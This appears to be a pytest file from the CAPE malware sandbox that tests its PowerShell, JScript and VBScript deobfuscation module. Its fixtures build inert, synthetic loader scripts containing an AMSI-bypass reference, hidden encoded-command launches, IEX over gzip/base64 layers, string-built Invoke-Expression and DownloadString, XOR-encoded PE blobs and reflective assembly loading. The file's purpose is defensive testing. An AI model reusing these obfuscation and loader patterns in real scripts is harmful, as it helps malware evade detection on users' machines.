# Copyright (C) 2010-2015 Cuckoo Foundation, 2016-2026 CAPE developers.
# This file is part of CAPE Sandbox - http://www.capesandbox.com
# See the file 'docs/LICENSE' for copying permission.

"""Tests for the scripts processing module (PowerShell, JScript, VBScript and .NET).

All content here is synthetic and inert: tiny PE headers that do not run, a
hand-built x64 code block that only does arithmetic, and a fake URL.
"""

import base64
import gzip
import hashlib
import json
import os
import random
import struct

import pytest

from lib.cuckoo.common.integrations import script_analysis as sa

pytest.importorskip("capstone")


# --------------------------------------------------------------------------- fixtures


def tiny_pe(dll=True, x64=False, clr=False, size=2048):
    """Minimal PE headers that pefile parses (not runnable)."""
    e_lfanew = 0x80
    mz = bytearray(b"MZ" + b"\x00" * (e_lfanew - 2))
    struct.pack_into("<I", mz, 0x3C, e_lfanew)
    opt_size = 0xF0 if x64 else 0xE0
    fh = struct.pack("<HHIIIHH", 0x8664 if x64 else 0x14C, 1, 0, 0, 0, opt_size, 0x0102 | (0x2000 if dll else 0))
    opt = bytearray(opt_size)
    struct.pack_into("<H", opt, 0, 0x20B if x64 else 0x10B)
    struct.pack_into("<I", opt, 16, 0x1000)
    struct.pack_into("<II", opt, 32, 0x1000, 0x200)
    struct.pack_into("<I", opt, 56, 0x2000)
    struct.pack_into("<I", opt, 60, 0x200)
    struct.pack_into("<I", opt, 108 if x64 else 92, 16)
    if clr:
        struct.pack_into("<II", opt, (112 if x64 else 96) + 14 * 8, 0x1008, 0x48)
    sect = struct.pack("<8sIIIIIIHHI", b".text\x00\x00\x00", 0x1000, 0x1000, 0x200, 0x200, 0, 0, 0, 0, 0x60000020)
    data = bytes(mz) + b"PE\x00\x00" + fh + bytes(opt) + sect
    data += b"\x00" * (0x200 - len(data))
    return data + bytes((i * 7 + 3) % 251 for i in range(size - len(data)))


def code_blob(n=48):
    """Coherent x64 code: prologue, a counted loop, simple arithmetic, epilogue, ret."""
    out = bytearray(b"\x55\x48\x89\xe5\x48\x83\xec\x20\xb9\x10\x00\x00\x00\x31\xc0\x01\xc8\xff\xc9\x75\xfa")
    for i in range(n):
        out += b"\xb8" + struct.pack("<I", 0x1000 + i) + b"\x48\x89\xc2\x48\x31\xd0\x50\x58"
    out += b"\x48\x83\xc4\x20\x5d\xc3"
    return bytes(out)


def b64(data):
    return base64.b64encode(data).decode()


def enc_cmd(text):
    return base64.b64encode(text.encode("utf-16le")).decode()


def scenario():
    pe32_net = tiny_pe(clr=True, size=3000)
    pe64 = tiny_pe(size=2200, x64=True)
    xored_pe = bytes(b ^ 0x5A for b in tiny_pe(size=1500))
    noise = bytes((i * 131 + 17) % 256 for i in range(700))
    pe64_b64 = b64(pe64)
    half = len(pe64_b64) // 2
    layer2 = "\n".join(
        [
            "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')",
            "$u='hxxp://update-check[.]invalid/a'",
            "$p1='" + pe64_b64[:half] + "'",
            "$p1+='" + pe64_b64[half:] + "'",
            "$bin=[Convert]::FromBase64String($p1)",
            "$r='" + b64(b"Write-Output 'hidden stage'")[::-1] + "'",
            "[Byte[]] $sc = " + ",".join(f"0x{b:02x}" for b in code_blob()),
            "$x=[Convert]::FromBase64String('" + b64(xored_pe) + "'); for($i=0;$i -lt $x.Length;$i++){$x[$i]=$x[$i] -bxor 0x5A}",
            "$junk=[Convert]::FromBase64String('" + b64(noise) + "')",
            "$cmd=('Invo'+'ke-Ex'+'pression')",
            "$f=(\"{1}{0}\" -f 'String','Download')",
        ]
    )
    layer1 = (
        "$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String('"
        + b64(gzip.compress(layer2.encode()))
        + "'))\nIEX (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()"
    )
    layer3 = "$a=[Convert]::FromBase64String('" + b64(pe32_net) + "')\n[Reflection.Assembly]::Load($a)"
    return {"layer1": layer1, "layer2": layer2, "layer3": layer3, "pe32_net": pe32_net, "pe64": pe64}


def ps_events(texts, pid=4312, split=None):
    events, rid = [], 1000
    for n, text in enumerate(texts):
        sbid = f"00000000-0000-0000-0000-{n:012d}"
        size = (split or {}).get(n)
        parts = [text[i : i + size] for i in range(0, len(text), size)] if size else [text]
        for m, part in enumerate(parts, 1):
            events.append(
                {
                    "eid": "4104",
                    "channel": "Microsoft-Windows-PowerShell/Operational",
                    "record_id": rid,
                    "time": f"2026-12-01 22:01:0{n + 4}.000000",
                    "pid": pid,
                    "data": {
                        "MessageNumber": str(m),
                        "MessageTotal": str(len(parts)),
                        "ScriptBlockText": part,
                        "ScriptBlockId": "{" + sbid + "}",
                        "Path": "",
                    },
                }
            )
            rid += 1
    return events


PROCS = lambda layer1: {  # noqa: E731
    4312: {
        "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "command_line": "powershell.exe -nop -w hidden -enc " + enc_cmd(layer1),
        "time": "2026-12-01 22:01:03.000000",
    }
}


# --------------------------------------------------------------------------- unit tests


class TestEvents:
    def test_record_from_json(self):
        rec = {
            "Event": {
                "System": {
                    "EventID": 4104,
                    "Channel": "Microsoft-Windows-PowerShell/Operational",
                    "EventRecordID": 77,
                    "TimeCreated": {"#attributes": {"SystemTime": "2026-12-01T22:01:05.123456Z"}},
                    "Execution": {"#attributes": {"ProcessID": 4312, "ThreadID": 1}},
                },
                "EventData": {"MessageNumber": 1, "MessageTotal": 1, "ScriptBlockText": "a", "ScriptBlockId": "x", "Path": None},
            }
        }
        out = sa._record_from_json(rec)
        assert out["eid"] == "4104" and out["pid"] == 4312 and out["record_id"] == 77
        assert out["time"] == "2026-12-01 22:01:05.123456"
        assert out["data"]["Path"] == "" and out["data"]["MessageNumber"] == "1"

    def test_record_from_xml(self):
        xml = (
            '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><EventID>4104</EventID>'
            '<TimeCreated SystemTime="2026-12-01T22:01:05.1Z"/><EventRecordID>9</EventRecordID>'
            '<Execution ProcessID="88" ThreadID="1"/><Channel>PowerShellCore/Operational</Channel></System>'
            '<EventData><Data Name="ScriptBlockText">Get-Date</Data><Data Name="ScriptBlockId">abc</Data></EventData></Event>'
        )
        out = sa._record_from_xml(xml)
        assert out["pid"] == 88 and out["channel"] == "PowerShellCore/Operational"
        assert out["data"]["ScriptBlockText"] == "Get-Date"

    def test_reassemble_out_of_order_and_duplicates(self):
        text = "A" * 50 + "B" * 50 + "C" * 7
        events = ps_events([text], split={0: 50})
        events = list(reversed(events)) + [events[0]]  # reversed plus a duplicate part
        blocks = sa.reassemble_script_blocks(events)
        assert len(blocks) == 1
        assert blocks[0]["text"] == text
        assert blocks[0]["complete"] and blocks[0]["parts_seen"] == 3 and blocks[0]["total"] == 3

    def test_blocks_are_not_merged_by_task(self):
        events = ps_events(["first", "second"], pid=1) + ps_events(["third"], pid=2)
        events[-1]["data"]["ScriptBlockId"] = "{ffffffff-0000-0000-0000-000000000000}"
        blocks = sa.reassemble_script_blocks(events)
        assert sorted(b["text"] for b in blocks) == ["first", "second", "third"]

    def test_encoded_command(self):
        for flag in ("-enc", "-e", "-EncodedCommand", "/ec", "\u2013enc"):
            assert sa.decode_encoded_command(f"powershell.exe -nop {flag} {enc_cmd('Get-Date')}") == "Get-Date"
        assert sa.decode_encoded_command("powershell.exe -c Get-Date") is None


class TestStrings:
    def test_variables_and_building(self):
        env, built = sa.resolve_variables("$a='Down'; $a+='load'\n$b=$a+'String'\n$c=('x','y','z') -join '-'\n$d='lit'")
        assert env["b"] == "DownloadString" and env["c"] == "x-y-z" and env["d"] == "lit"
        assert {"a", "b", "c"} <= built and "d" not in built

    def test_format_replace_and_chars(self):
        env, _ = sa.resolve_variables(
            "$f=\"{1}{0}\" -f 'Expression','Invoke-'\n$r='Iqqex'.Replace('qq','')\n$s='aXbX' -replace 'X','Y'"
        )
        assert env["f"] == "Invoke-Expression" and env["r"] == "Iex" and env["s"] == "aYbY"
        assert "AMSI" in sa.inline_expressions("[char]65+[char]77+[char]0x53+[char]73", {})

    def test_interpolated_strings_are_not_guessed(self):
        env, _ = sa.resolve_variables('$a="x$env:temp"')
        assert "a" not in env

    def test_decode_base64_gzip(self):
        data, chain = sa.decode_string(b64(gzip.compress(b"Write-Host hello from a nested layer")), {"base64", "gzip"}, [])
        assert data == b"Write-Host hello from a nested layer" and chain == ["base64", "gzip"]

    def test_decode_reversed_base64(self):
        data, chain = sa.decode_string(b64(b"Write-Output 'hidden stage'")[::-1], set(), [])
        assert data == b"Write-Output 'hidden stage'" and chain == ["reverse string", "base64"]

    def test_decode_xor_hint(self):
        pe = tiny_pe(size=1200)
        data, chain = sa.decode_string(b64(bytes(b ^ 0x21 for b in pe)), {"base64", "xor"}, [0x21])
        assert data == pe and chain == ["base64", "xor 0x21"]

    def test_decode_blind_xor_pe(self):
        pe = tiny_pe(size=1200)
        data, chain = sa.decode_string(b64(bytes(b ^ 0x37 for b in pe)), {"base64"}, [])
        assert data == pe and chain[-1] == "xor 0x37"

    def test_identifiers_are_not_decoded(self):
        for word in ("Set-ExecutionPolicyBypassForTesting", "SystemManagementAutomationAmsiUtils", "abcdefghijklmnop"):
            assert sa.decode_string(word, set(), []) == (None, None)

    def test_number_arrays(self):
        out = sa.number_arrays(
            "[Byte[]] $b = " + ",".join(str(i) for i in range(40)) + "\n$c=[char[]](" + ",".join(["65"] * 20) + ")"
        )
        kinds = {chain[0]: value for value, chain, _ in out}
        assert kinds["byte array"] == bytes(range(40)) and kinds["char array"] == "A" * 20


class TestPayloadChecks:
    def test_file_type(self):
        assert sa.file_type(tiny_pe(clr=True)) == "PE32 executable (DLL) .NET assembly"
        assert sa.file_type(tiny_pe(x64=True, dll=False)) == "PE32+ executable (EXE)"
        assert sa.file_type(bytes(range(256)) * 4) is None

    def test_valid_code(self):
        result = sa.shellcode_validity(code_blob())
        assert result["valid"] and result["arch"] == "x64"

    def test_known_stubs_from_shellcode_tests(self):
        stubs = pytest.importorskip("tests.test_shellcode_check")
        for stub in (stubs.MSF_STYLE_X86, stubs.MSF_STYLE_X64):
            assert sa.shellcode_validity(stub)["valid"]

    def test_random_zero_and_text_are_not_code(self):
        rng = random.Random(1337)
        assert not any(sa.shellcode_validity(rng.randbytes(800))["valid"] for _ in range(300))
        assert not sa.shellcode_validity(bytes(1024))["valid"]
        assert not sa.shellcode_validity(b"The quick brown fox jumps over the lazy dog. " * 20)["valid"]


class TestAnalysis:
    def run(self, sc):
        events = list(reversed(ps_events([sc["layer1"], sc["layer2"], "prompt"], split={1: 900})))
        amsi = [
            {
                "text": sc["layer3"],
                "pid": 4312,
                "time": "2026-12-01 22:01:07.400000",
                "app": "PowerShell_C:\\x\\powershell.exe_10.0",
                "truncated": False,
                "source": "AMSI ETW",
            },
            {
                "text": sc["layer2"],
                "pid": 4312,
                "time": "2026-12-01 22:01:05.100000",
                "app": "PowerShell_x",
                "truncated": False,
                "source": "AMSI ETW",
            },
        ]
        return sa.ScriptAnalysis().run(events, amsi, PROCS(sc["layer1"]))

    def test_layers_link_and_merge(self):
        sc = scenario()
        report = self.run(sc).report()
        layers = {layer["text"]: layer for layer in report["layers"]}
        l1, l2, l3 = layers[sc["layer1"]], layers[sc["layer2"]], layers[sc["layer3"]]
        assert sorted(l1["sources"]) == ["4104", "Cmdline"]
        assert sorted(l2["sources"]) == ["4104", "AMSI ETW"] and l2["parts"].endswith("/11")
        assert l2["parent_id"] == l1["id"] and l2["decoded_from"] == ["base64", "gzip"] and l2["depth"] == 2
        assert l3["sources"] == ["AMSI ETW"] and l3["missing_4104"] and not l2["missing_4104"]
        assert layers["prompt"]["benign"] and report["summary"]["benign_hidden"] == 1
        assert l1["process"] == "powershell.exe"

    def test_amsi_only_string_is_its_own_layer(self):
        inner = "Write-Output '" + "x" * 120 + "'"
        outer = "$n=1\nIEX '" + inner.replace("'", "''") + "'"
        amsi = [
            {"text": inner, "pid": 4312, "time": "2026-12-01 22:01:09.000000", "app": "", "truncated": False, "source": "amsidump"}
        ]
        report = sa.ScriptAnalysis().run(ps_events([outer]), amsi, {}).report()
        layers = {layer["text"]: layer for layer in report["layers"]}
        child = layers[inner]
        assert child["missing_4104"] and child["relation"] == "literal"
        assert child["parent_id"] == layers[outer]["id"] and child["depth"] == 2

    def test_strings(self):
        sc = scenario()
        report = self.run(sc).report()
        l2 = next(layer for layer in report["layers"] if layer["text"] == sc["layer2"])
        values = {s["value"]: s["chain"] for s in l2["strings"]}
        assert values["Write-Output 'hidden stage'"] == ["reverse string", "base64"]
        assert values["Invoke-Expression"] == ["string building"]
        assert values["DownloadString"] == ["string building"]
        l1 = next(layer for layer in report["layers"] if layer["text"] == sc["layer1"])
        # the decoded layer is referenced, not analysed again under layer 1
        assert [s.get("layer_id") for s in l1["strings"]] == [l2["id"]] and not l1["payloads"]

    def test_payloads(self):
        sc = scenario()
        analysis = self.run(sc)
        payloads = {p["sha256"]: p for p in analysis.report()["payloads"]}
        pe64 = payloads[hashlib.sha256(sc["pe64"]).hexdigest()]
        assert pe64["chain"] == ["string building", "base64"] and pe64["code"] == sa.SCRIPT_PAYLOAD
        net = payloads[hashlib.sha256(sc["pe32_net"]).hexdigest()]
        assert net["type"].endswith(".NET assembly")
        shellcode = payloads[hashlib.sha256(code_blob()).hexdigest()]
        assert shellcode["code"] == sa.SCRIPT_SHELLCODE and shellcode["chain"] == ["byte array"]
        assert any(p["chain"][-1] == "xor 0x5a" for p in payloads.values())
        rejected = [p for p in payloads.values() if p["status"] == "rejected"]
        assert len(rejected) == 1 and rejected[0]["type"] == "Data"
        # pieces of the built base64 are not decoded on their own
        assert len(payloads) == 5
        assert {p["sha256"] for p, _ in analysis.payload_data()} == {p for p in payloads if payloads[p]["status"] != "rejected"}


class TestProcessingModule:
    def test_run(self, tmp_path, monkeypatch):
        from modules.processing import scripts as module

        sc = scenario()
        analysis_path = tmp_path / "analyses" / "1"
        (analysis_path / "aux" / "amsi_etw").mkdir(parents=True)
        (analysis_path / "procdump").mkdir()
        (analysis_path / "CAPE").mkdir()
        # AMSI ETW: layer 3 only
        (analysis_path / "aux" / "amsi_etw" / "abcd.txt").write_text(sc["layer3"])
        event = {
            "EventHeader": {"ProcessId": 4312, "TimeStamp": 134090000000000000},
            "appname": "PowerShell_C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe_10.0",
            "contentname": "",
            "contentsize": len(sc["layer3"]) * 2,
            "dump_path": "aux/amsi_etw/abcd.txt",
        }
        (analysis_path / "aux" / "amsi_etw" / "amsi.jsonl").write_text(json.dumps(event) + "\n")
        # capemon amsidump of layer 2 (UTF-16LE) and a process dump holding the 64-bit PE
        (analysis_path / "CAPE" / "amsibuf").write_bytes(sc["layer2"].encode("utf-16le"))
        (analysis_path / "procdump" / "dump.bin").write_bytes(sc["pe64"])
        (analysis_path / "files.json").write_text(
            json.dumps(
                {
                    "path": "CAPE/amsibuf",
                    "filepath": "",
                    "pids": [4312],
                    "ppids": [],
                    "metadata": "106;?C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe;?;?",
                    "category": "CAPE",
                }
            )
            + "\n"
        )
        events = ps_events([sc["layer1"], sc["layer2"]])
        monkeypatch.setattr(module, "read_evtx_zip", lambda path, tmp: (events, []))
        monkeypatch.setattr(module, "deduplicate_file_to_storage", lambda *a, **k: None)
        monkeypatch.setattr(module, "get_cape_external_dir", lambda: str(tmp_path))

        proc = module.Scripts()
        proc.set_path(str(analysis_path))
        proc.set_options({"min_payload_size": 512, "add_payloads": True})
        result = proc.run()

        ps = result["powershell"]
        assert result["engines"] == ["powershell"]
        layer2 = next(layer for layer in ps["layers"] if layer["text"] == sc["layer2"])
        assert "amsidump" in layer2["sources"]
        by_sha = {p["sha256"]: p for p in ps["payloads"]}
        assert by_sha[hashlib.sha256(sc["pe64"]).hexdigest()]["status"] == "already_captured"
        assert by_sha[hashlib.sha256(sc["pe64"]).hexdigest()]["captured"]["category"] == "Process dump"
        added = [p for p in ps["payloads"] if p["status"] == "added"]
        assert len(added) == 3 and ps["summary"]["payloads"]["added"] == 3
        for p in added:
            assert (analysis_path / "CAPE" / p["sha256"]).exists()
        entries = [json.loads(line) for line in (analysis_path / "files.json").read_text().splitlines()]
        codes = sorted(int(e["metadata"].split(";?")[0]) for e in entries[1:])
        assert codes == sorted(p["code"] for p in added)
        assert all(e["pids"] == [4312] for e in entries[1:])
        layer_ids = {layer["sha256"]: layer["id"] for layer in ps["layers"]}
        for e in entries[1:]:
            src = e["extracted_from_script"]
            assert src["engine"] == "PowerShell" and layer_ids[src["sha256"]] == src["layer_id"]
        # libmagic describes every extracted blob, accepted or rejected
        assert all(p.get("file_type") for p in ps["payloads"])
        assert any(p["file_type"].startswith("PE32") for p in added)
        for layer in ps["layers"]:
            assert (analysis_path / "scripts" / f"{layer['sha256']}.ps1").exists()

        # reprocessing: own payloads are not "already captured" and are not written twice
        result2 = proc.run()
        assert sorted(p["status"] for p in result2["powershell"]["payloads"]) == sorted(p["status"] for p in ps["payloads"])
        assert len((analysis_path / "files.json").read_text().splitlines()) == len(entries)

    def test_nothing_collected(self, tmp_path):
        from modules.processing import scripts as module

        proc = module.Scripts()
        proc.set_path(str(tmp_path))
        proc.set_options({})
        assert proc.run() is None


class TestMonitorCommandLines:
    def test_environ_from_bson(self, tmp_path):
        bson = pytest.importorskip("bson")
        cmd = "powershell.exe -NoProfile -EncodedCommand " + enc_cmd("Write-Output 'CAPE scripts module test'")
        messages = [
            {
                "type": "info",
                "I": 0,
                "name": "__process__",
                "category": "__notification__",
                "args": ["TimeLow", "TimeHigh", "ProcessIdentifier", "ParentProcessIdentifier", "ModulePath"],
            },
            {
                "I": 0,
                "T": 1,
                "t": 0,
                "args": [0xD53E8000, 0x01DB0000, 3252, 11368, b"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"],
            },
            {"type": "info", "I": 1, "name": "__environ__", "category": "__notification__", "args": ["UserName", "CommandLine"]},
            {"I": 1, "T": 1, "t": 0, "args": [b"user", cmd.encode()]},
            {"type": "info", "I": 2, "name": "NtClose", "category": "system", "args": ["Handle"]},
            {"I": 2, "T": 1, "t": 0, "args": [4]},
        ]
        logs = tmp_path / "logs"
        logs.mkdir()
        (logs / "3252.bson").write_bytes(b"".join(bson.encode(m) for m in messages))
        (logs / "broken.bson").write_bytes(b"\x05\x00")
        procs = sa.collect_monitor_processes(str(logs))
        assert procs[3252]["command_line"] == cmd
        assert procs[3252]["image"].endswith("powershell.exe")
        report = sa.ScriptAnalysis().run([], [], procs).report()
        assert report["layers"][0]["text"] == "Write-Output 'CAPE scripts module test'"
        assert report["layers"][0]["sources"] == ["Cmdline"] and report["layers"][0]["process"] == "powershell.exe"

    def test_missing_evtx_parser_warns(self, tmp_path, monkeypatch, caplog):
        zip_path = tmp_path / "evtx.zip"
        import zipfile

        with zipfile.ZipFile(zip_path, "w") as zf:
            zf.writestr("1_Microsoft-Windows-PowerShell%4Operational.evtx", b"")
        monkeypatch.setattr(sa, "HAVE_EVTX_RS", False)
        monkeypatch.setattr(sa, "HAVE_EVTX", False)
        with caplog.at_level("WARNING"):
            assert sa.read_evtx_zip(str(zip_path), str(tmp_path)) == ([], [])
        assert "no evtx parser" in caplog.text


# --------------------------------------------------------------------------- YARA on script layers

YARA_LAYER = "Write-Output 'CAPE yara layer marker'\r\nWrite-Output 'second line'"
BIN_RULE = 'rule ScriptsBinTest { strings: $a = "yara layer marker" condition: $a }'
SCRIPT_RULE = 'rule ScriptsOnlyTest { meta: description = "scripts category test" strings: $a = "CAPE yara layer" condition: $a }'
# only matches the normalised copy: "\r\n" becomes "\n"
NORMALISED_RULE = 'rule ScriptsNormalisedTest { strings: $a = "marker\'\\nWrite-Output" condition: $a }'
CAPE_RULE = 'rule ScriptsFamilyTest { meta: cape_type = "ScriptFam Payload" strings: $a = "second line" condition: $a }'


@pytest.fixture
def yara_env(tmp_path, monkeypatch):
    """A private CAPE root for YARA rules, with File's compiled-rule cache reset."""
    pytest.importorskip("yara_x")
    from lib.cuckoo.common import objects
    from modules.processing import scripts as module

    root = tmp_path / "root"
    for base in ("data", "custom"):
        for category in ("binaries", "urls", "memory", "CAPE", "macro", "monitor", "scripts"):
            (root / base / "yara" / category).mkdir(parents=True)
    (root / "data" / "yara" / "binaries" / "bin.yar").write_text(BIN_RULE)
    (root / "data" / "yara" / "CAPE" / "fam.yar").write_text(CAPE_RULE)
    monkeypatch.setattr(objects, "CUCKOO_ROOT", str(root))
    monkeypatch.setattr(module, "CUCKOO_ROOT", str(root))
    monkeypatch.setattr(objects.File, "yara_rules", {})
    monkeypatch.setattr(objects.File, "yara_initialized", False)
    monkeypatch.setattr(objects.File, "yara_uncompilable", {})
    monkeypatch.setattr(module, "get_cape_external_dir", lambda: str(tmp_path))
    monkeypatch.setattr(module, "read_evtx_zip", lambda path, tmp: ([], []))

    calls = []
    real_get_yara = objects.File.get_yara

    def spy(self, category="binaries", externals=None):
        calls.append((os.path.basename(os.path.dirname(self.file_path)), os.path.basename(self.file_path), category))
        return real_get_yara(self, category=category, externals=externals)

    monkeypatch.setattr(objects.File, "get_yara", spy)
    return {"root": root, "calls": calls, "module": module, "objects": objects}


def run_scripts(tmp_path, module, events=(), amsi_dump=None, options=None, results=None):
    analysis_path = tmp_path / "analyses" / "7"
    analysis_path.mkdir(parents=True, exist_ok=True)
    if amsi_dump is not None:
        (analysis_path / "CAPE").mkdir(exist_ok=True)
        (analysis_path / "CAPE" / "amsibuf").write_bytes(amsi_dump)
        (analysis_path / "files.json").write_text(
            json.dumps(
                {
                    "path": "CAPE/amsibuf",
                    "pids": [4312],
                    "metadata": "106;?C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe;?;?",
                    "category": "CAPE",
                }
            )
            + "\n"
        )
    module.read_evtx_zip = lambda path, tmp: (list(events), [])
    proc = module.Scripts(results if results is not None else {})
    proc.set_path(str(analysis_path))
    proc.set_options({"add_payloads": True, "yara": True, "malfamily": True, **(options or {})})
    return proc, proc.run()


def layer_of(result, text):
    return next(layer for layer in result["powershell"]["layers"] if layer["text"] == text)


class TestScriptsYara:
    def test_no_scripts_rules_skips_category(self, tmp_path, yara_env, caplog):
        with caplog.at_level("WARNING"):
            _, result = run_scripts(tmp_path, yara_env["module"], events=ps_events([YARA_LAYER]))
        categories = {c for _, _, c in yara_env["calls"]}
        assert categories == {"binaries", "CAPE"}
        assert "produced no rules" not in caplog.text and "Missing Yara directory" not in caplog.text
        layer = layer_of(result, YARA_LAYER)
        assert [h["name"] for h in layer["yara"]] == ["ScriptsBinTest"]

    def test_scripts_rule_shown_under_yara(self, tmp_path, yara_env):
        (yara_env["root"] / "custom" / "yara" / "scripts" / "s.yar").write_text(SCRIPT_RULE)
        other = "Write-Output 'unrelated layer'"
        _, result = run_scripts(tmp_path, yara_env["module"], events=ps_events([YARA_LAYER, other]))
        layer = layer_of(result, YARA_LAYER)
        assert sorted(h["name"] for h in layer["yara"]) == ["ScriptsBinTest", "ScriptsOnlyTest"]
        assert layer_of(result, other)["yara"] == []
        assert result["powershell"]["summary"]["yara"]["rules"] == ["ScriptsBinTest", "ScriptsOnlyTest"]

    def test_binaries_scripts_and_cape_rules_all_scan_a_layer(self, tmp_path, yara_env):
        """One layer, one rule in each category: every category's hit is reported, with its category."""
        (yara_env["root"] / "custom" / "yara" / "scripts" / "s.yar").write_text(SCRIPT_RULE)
        _, result = run_scripts(tmp_path, yara_env["module"], events=ps_events([YARA_LAYER]))
        layer = layer_of(result, YARA_LAYER)
        assert {h["name"]: h["categories"] for h in layer["yara"]} == {
            "ScriptsBinTest": ["binaries"],
            "ScriptsOnlyTest": ["scripts"],
        }
        assert {h["name"]: h["categories"] for h in layer["cape_yara"]} == {"ScriptsFamilyTest": ["CAPE"]}
        scanned = {(c[2]) for c in yara_env["calls"] if c[1] == layer["sha256"] + ".ps1"}
        assert scanned == {"binaries", "scripts", "CAPE"}

    def test_same_rule_in_binaries_and_scripts_is_one_hit(self, tmp_path, yara_env):
        (yara_env["root"] / "custom" / "yara" / "scripts" / "dup.yar").write_text(BIN_RULE)
        _, result = run_scripts(tmp_path, yara_env["module"], events=ps_events([YARA_LAYER]))
        (hit,) = layer_of(result, YARA_LAYER)["yara"]
        assert hit["name"] == "ScriptsBinTest" and hit["categories"] == ["binaries", "scripts"]

    def test_utf16_amsi_buffer_hits_through_normalised_copy(self, tmp_path, yara_env):
        (yara_env["root"] / "custom" / "yara" / "scripts" / "n.yar").write_text(NORMALISED_RULE)
        _, result = run_scripts(tmp_path, yara_env["module"], amsi_dump=YARA_LAYER.encode("utf-16le"))
        layer = result["powershell"]["layers"][0]
        assert layer["sources"] == ["amsidump"]
        names = {h["name"] for h in layer["yara"]}
        assert {"ScriptsNormalisedTest", "ScriptsBinTest"} <= names
        assert len(layer["yara"]) == len(names)  # merged by rule name

    def test_cape_rule_sets_family(self, tmp_path, yara_env):
        results = {}
        _, result = run_scripts(tmp_path, yara_env["module"], events=ps_events([YARA_LAYER]), results=results)
        layer = layer_of(result, YARA_LAYER)
        assert [h["name"] for h in layer["cape_yara"]] == ["ScriptsFamilyTest"] and layer["families"] == ["ScriptFam"]
        assert results["detections"] == [{"family": "ScriptFam", "details": [{"Yara": layer["sha256"]}]}]
        assert results["detections2pid"] == {"4312": ["ScriptFam"]}

    def test_malfamily_off_keeps_hit_without_family(self, tmp_path, yara_env):
        results = {}
        _, result = run_scripts(
            tmp_path, yara_env["module"], events=ps_events([YARA_LAYER]), options={"malfamily": False}, results=results
        )
        layer = layer_of(result, YARA_LAYER)
        assert [h["name"] for h in layer["cape_yara"]] == ["ScriptsFamilyTest"]
        assert "detections" not in results and "families" not in layer

    def test_same_layer_from_two_sources_scanned_once(self, tmp_path, yara_env):
        text = YARA_LAYER.replace("\r\n", "\n")
        _, result = run_scripts(tmp_path, yara_env["module"], events=ps_events([text]), amsi_dump=text.encode("utf-8"))
        layer = layer_of(result, text)
        assert sorted(layer["sources"]) == ["4104", "amsidump"]
        assert len(yara_env["calls"]) == 2  # one file, binaries + CAPE
        assert [h["name"] for h in layer["yara"]] == ["ScriptsBinTest"]

    def test_yara_off(self, tmp_path, yara_env):
        _, result = run_scripts(tmp_path, yara_env["module"], events=ps_events([YARA_LAYER]), options={"yara": False})
        layer = layer_of(result, YARA_LAYER)
        assert yara_env["calls"] == [] and "yara" not in layer and "cape_yara" not in layer
        assert result["powershell"]["summary"]["yara"]["enabled"] is False

    def test_submitted_script_is_a_layer(self, tmp_path, yara_env):
        analysis_path = tmp_path / "analyses" / "7"
        analysis_path.mkdir(parents=True)
        sample = tmp_path / "sample.ps1"
        sample.write_bytes(b"\xff\xfe" + YARA_LAYER.encode("utf-16le"))
        (analysis_path / "binary").symlink_to(sample)
        module = yara_env["module"]
        module.read_evtx_zip = lambda path, tmp: ([], [])
        proc = module.Scripts({})
        proc.set_path(str(analysis_path))
        proc.set_task({"category": "file", "target": str(sample), "package": "ps1"})
        proc.set_options({"yara": True, "malfamily": False})
        result = proc.run()
        layer = result["powershell"]["layers"][0]
        assert layer["sources"] == ["Submitted"] and layer["text"] == YARA_LAYER
        assert {h["name"] for h in layer["yara"]} == {"ScriptsBinTest"}

    def test_normalise_for_yara(self):
        assert sa.normalise_for_yara("a\r\nB`c\r".encode("utf-16le")) == b"a\nB`c\n"
        assert sa.normalise_for_yara(b"\xff\xfe" + "x\r\ny".encode("utf-16le")) == b"x\ny"
        assert sa.normalise_for_yara(b"keep CASE ^ `n\x00") == b"keep CASE ^ `n"


class TestPayloadPresentation:
    def test_type_names_carry_the_engine(self):
        assert sa.SCRIPTS_CODE_MAPPING[sa.SCRIPT_PAYLOAD] == "PowerShell Script Extracted Payload"
        assert sa.SCRIPTS_CODE_MAPPING[sa.SCRIPT_SHELLCODE] == "PowerShell Script Extracted Shellcode"

    def test_magic_follows_symlinks(self, tmp_path):
        magic = pytest.importorskip("magic")
        from lib.cuckoo.common.path_utils import magic_from_file

        target = tmp_path / "real.bin"
        target.write_bytes(code_blob())
        link = tmp_path / "link"
        link.symlink_to(target)
        result = magic_from_file(str(link), magic_module=magic)
        assert result and "symbolic link" not in result
        assert result == magic_from_file(str(target), magic_module=magic)


# --------------------------------------------------------------------------- JScript, VBScript, .NET


def wsh_scenario():
    """Inert JScript and VBScript that rebuild a base64 blob of a tiny PE header."""
    pe = tiny_pe(dll=False, size=4096)
    blob = b64(pe)
    half = len(blob) // 2
    js = (
        f'var a = "{blob[:half]}";\n'
        f'a += "{blob[half:]}";\n'
        "var u = String.fromCharCode(104,116,116,112,58,47,47,101,120,97,109,112,108,101,46,105,110,118,97,108,105,100);\n"
        'var x = new ActiveXObject("MSXML2.DOMDocument").createElement("b"); x.dataType = "bin.base64"; x.text = a;\n'
    )
    vbs = (
        "Dim s\n"
        f's = "{blob[:half]}"\n'
        f's = s & "{blob[half:]}"\n'
        'u = Chr(104) & Chr(116) & Chr(116) & Chr(112) & Chr(58) & Chr(47) & Chr(47) & "example.invalid"\n'
        '\' a comment "with a string" that is not code\n'
        'Set x = CreateObject("MSXML2.DOMDocument").createElement("b")\n'
        'x.DataType = "bin.base64"\n'
    )
    return {"pe": pe, "js": js, "vbs": vbs}


def amsi_item(engine, text, pid=200, source="AMSI ETW"):
    return {"engine": engine, "text": text, "pid": pid, "time": "2026-12-01 10:00:00", "source": source, "raw": text.encode()}


class TestEngineHelpers:
    def test_classify_amsi_app(self):
        assert sa.classify_amsi_app("PowerShell_C:\\Windows\\...\\powershell.exe_10.0") == "powershell"
        assert sa.classify_amsi_app("JScript") == "jscript"
        assert sa.classify_amsi_app("jscript9") == "jscript"
        assert sa.classify_amsi_app("VBScript") == "vbscript"
